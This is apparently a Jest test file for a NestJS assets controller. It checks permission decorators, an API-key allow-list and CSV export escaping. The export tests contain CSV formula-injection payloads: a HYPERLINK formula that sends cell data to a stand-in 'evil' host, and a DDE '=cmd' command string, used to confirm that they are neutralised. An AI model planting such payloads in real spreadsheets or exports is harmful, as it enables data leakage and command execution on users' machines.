import { ApiKeyAccess } from '@/common/decorators/api-key-access.decorator';
import { WorkspacePermissions } from '@/common/decorators/workspace-permissions.decorator';
import { Reflector } from '@nestjs/core';
import { AssetsController } from './assets.controller';

describe('AssetsController workspace permission guards', () => {
  const reflector = new Reflector();

  const cases: Array<[string, string, string[]]> = [
    ['getAssetsInWorkspace', 'GET /', ['asset.read']],
    ['getIpAssets', 'GET /ip', ['asset.read']],
    ['getHostAssets', 'GET /host', ['asset.read']],
    ['getPortAssets', 'GET /port', ['asset.read']],
    ['getUrlAssets', 'GET /url', ['asset.read']],
    ['discoverUrls', 'POST /url/discover', ['asset.write']],
    ['getTechnologyAssets', 'GET /tech', ['asset.read']],
    ['getStatusCodeAssets', 'GET /status-code', ['asset.read']],
    ['getTlsAssets', 'GET /tls', ['asset.read']],
    ['getTagAssets', 'GET /tags', ['asset.read']],
    ['generateServiceTags', 'POST /service/tag/generate', ['asset.write']],
    ['getAssetById', 'GET /:id', ['asset.read']],
    ['updateAssetById', 'PATCH /:id', ['asset.write']],
    ['toggleAsset', 'POST /toggle', ['asset.write']],
    ['exportServicesToCSV', 'GET /services/export', ['asset.read']],
    ['getAssetServiceGraph', 'GET /:assetId/services', ['asset.read']],
  ];

  it.each(cases)('%s (%s) requires %j', (method, route, keys) => {
    const handler = (AssetsController.prototype as Record<string, unknown>)[
      method
    ] as object;
    const required = reflector.getAllAndOverride(WorkspacePermissions, [
      handler,
      AssetsController,
    ]);
    expect(required).toEqual(keys);
  });
});

describe('GET /assets/graph access control', () => {
  it('graph endpoint requires asset.read workspace access', () => {
    const reflector = new Reflector();
    const handler = AssetsController.prototype.getAssetGraph as object;
    const required = reflector.getAllAndOverride(WorkspacePermissions, [
      handler,
      AssetsController,
    ]);
    expect(required).toEqual(['asset.read']);
  });
});

describe('AssetsController API key allow-list', () => {
  const reflector = new Reflector();

  const allowsApiKey = (method: () => unknown): boolean =>
    reflector.getAllAndOverride(ApiKeyAccess, [method, AssetsController]) === true;

  const handlerNames = (): string[] =>
    Object.getOwnPropertyNames(AssetsController.prototype)
      .filter((name) => name !== 'constructor')
      .filter((name) => typeof AssetsController.prototype[name] === 'function');

  const open = ['getAssetsInWorkspace', 'getIpAssets', 'getHostAssets', 'getPortAssets', 'getUrlAssets', 'discoverUrls', 'getTechnologyAssets', 'getStatusCodeAssets', 'getTlsAssets', 'getTagAssets', 'getAssetGraph', 'generateServiceTags', 'getAssetServiceGraph', 'getAssetById', 'updateAssetById', 'toggleAsset', 'exportServicesToCSV'];

  it.each(open)('%s is open to API keys', (method) => {
    expect(allowsApiKey(AssetsController.prototype[method])).toBe(true);
  });

  it('opens no other route to API keys', () => {
    const opened = handlerNames()
      .filter((name) => allowsApiKey(AssetsController.prototype[name]))
      .sort();

    expect(opened).toEqual([...open].sort());
  });
});

describe('AssetsController.exportServicesToCSV', () => {
  const hostileDn = 'CN=x",=HYPERLINK("http://evil/?"&A1,"x"),';

  const exportWith = async (services: unknown[]) => {
    const assetsService = {
      exportServicesForCSV: jest.fn().mockResolvedValue(services),
    };
    const controller = new AssetsController(
      assetsService as never,
      {} as never,
      {} as never,
      {} as never,
      {} as never,
    );
    const res = { setHeader: jest.fn(), send: jest.fn() };
    await controller.exportServicesToCSV('ws-1', res as never);
    return (res.send.mock.calls[0][0] as string).split('\n');
  };

  it('quotes a hostile TLS subject DN so it stays one cell', async () => {
    const [, row] = await exportWith([
      {
        value: 'example.com',
        ports: [80, 443],
        techs: ['nginx'],
        tls: { subject_dn: hostileDn, host: '=1+1', sni: '@sni' },
      },
    ]);

    expect(row).toContain('"CN=x"",=HYPERLINK(""http://evil/?""&A1,""x""),"');
    expect(row).toContain('"\'=1+1"');
    expect(row).toContain('"\'@sni"');
  });

  it('neutralises a formula asset value and keeps one row per service', async () => {
    const lines = await exportWith([
      {
        value: "=cmd|' /C calc'!A0\r\n=1+1",
        ports: [],
        techs: [],
        tls: null,
      },
    ]);

    expect(lines).toHaveLength(2);
    expect(lines[1]).toBe(
      '"\'=cmd|\' /C calc\'!A0 =1+1","","","","","","","",""',
    );
  });
});
